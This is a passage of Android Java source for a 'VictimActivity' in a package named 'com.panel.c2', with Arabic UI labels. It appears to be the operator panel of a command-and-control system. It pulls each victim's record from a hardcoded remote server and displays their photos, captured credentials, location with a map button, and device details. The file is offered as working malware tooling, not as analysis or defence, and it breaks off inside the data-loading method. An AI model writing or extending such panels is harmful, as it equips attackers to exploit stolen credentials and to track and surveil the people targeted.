package com.panel.c2;

import android.graphics.BitmapFactory;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.view.Gravity;
import android.view.ViewGroup;
import android.widget.Button;
import android.widget.ImageView;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import androidx.appcompat.app.AppCompatActivity;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class VictimActivity extends AppCompatActivity {
    private static final String SERVER = "https://seh-4nqf.onrender.com";
    private final Handler ui = new Handler(Looper.getMainLooper());
    private String victimId;

    private TextView vTitle, vTime, vCreds, vLoc, vMeta;
    private LinearLayout imagesContainer;
    private Button mapBtn;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        victimId = getIntent().getStringExtra("id");
        if (victimId == null) { finish(); return; }

        ScrollView scroll = new ScrollView(this);
        scroll.setBackgroundColor(Color.parseColor("#07070A"));

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(44, 56, 44, 80);

        LinearLayout header = new LinearLayout(this);
        header.setOrientation(LinearLayout.HORIZONTAL);
        header.setGravity(Gravity.CENTER_VERTICAL);

        GradientDrawable backBg = new GradientDrawable();
        backBg.setColor(Color.parseColor("#1A1A24"));
        backBg.setCornerRadius(20);

        Button backBtn = new Button(this);
        backBtn.setText("رجوع");
        backBtn.setTextColor(Color.WHITE);
        backBtn.setTextSize(13);
        backBtn.setBackground(backBg);
        backBtn.setPadding(30, 0, 30, 0);
        backBtn.setOnClickListener(v -> finish());
        header.addView(backBtn);

        vTitle = new TextView(this);
        vTitle.setText("  ضحية");
        vTitle.setTextColor(Color.WHITE);
        vTitle.setTextSize(20);
        vTitle.setTypeface(null, Typeface.BOLD);
        vTitle.setLayoutParams(new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1));
        header.addView(vTitle);

        root.addView(header);

        vTime = new TextView(this);
        vTime.setTextColor(Color.parseColor("#6C6C7A"));
        vTime.setTextSize(12);
        vTime.setPadding(0, 12, 0, 24);
        root.addView(vTime);

        LinearLayout imgCard = makeCard();
        imgCard.addView(makeLabel("الصور"));
        imagesContainer = new LinearLayout(this);
        imagesContainer.setOrientation(LinearLayout.VERTICAL);
        imgCard.addView(imagesContainer);
        root.addView(imgCard);

        LinearLayout credsCard = makeCard();
        credsCard.addView(makeLabel("بيانات الاعتماد"));
        vCreds = new TextView(this);
        vCreds.setTextColor(Color.WHITE);
        vCreds.setTextSize(14);
        credsCard.addView(vCreds);
        root.addView(credsCard);

        LinearLayout locCard = makeCard();
        locCard.addView(makeLabel("الموقع"));
        vLoc = new TextView(this);
        vLoc.setTextColor(Color.WHITE);
        vLoc.setTextSize(14);
        locCard.addView(vLoc);

        GradientDrawable mapBg = new GradientDrawable();
        mapBg.setColor(Color.parseColor("#0A84FF"));
        mapBg.setCornerRadius(20);

        mapBtn = new Button(this);
        mapBtn.setText("فتح في الخرائط");
        mapBtn.setBackground(mapBg);
        mapBtn.setTextColor(Color.WHITE);
        mapBtn.setTextSize(13);
        mapBtn.setTypeface(null, Typeface.BOLD);
        mapBtn.setOnClickListener(v -> openMap());
        LinearLayout.LayoutParams mlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        mlp.setMargins(0, 16, 0, 0);
        mapBtn.setLayoutParams(mlp);
        locCard.addView(mapBtn);
        root.addView(locCard);

        LinearLayout metaCard = makeCard();
        metaCard.addView(makeLabel("معلومات الجهاز"));
        vMeta = new TextView(this);
        vMeta.setTextColor(Color.WHITE);
        vMeta.setTextSize(13);
        metaCard.addView(vMeta);
        root.addView(metaCard);

        scroll.addView(root);
        setContentView(scroll);

        load();
    }

    private LinearLayout makeCard() {
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(Color.parseColor("#111116"));
        bg.setCornerRadius(32);
        bg.setStroke(1, Color.parseColor("#1E1E28"));

        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setBackground(bg);
        card.setPadding(32, 32, 32, 32);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.setMargins(0, 0, 0, 20);
        card.setLayoutParams(lp);
        return card;
    }

    private TextView makeLabel(String text) {
        TextView tv = new TextView(this);
        tv.setText(text);
        tv.setTextColor(Color.parseColor("#0A84FF"));
        tv.setTextSize(14);
        tv.setTypeface(null, Typeface.BOLD);
        tv.setPadding(0, 0, 0, 16);
        return tv;
    }

    private void load() {
        new Thread(() -> {
            try {
                String resp = httpGet(SERVER + "/api/victim/" + victimId);
                JSONObject v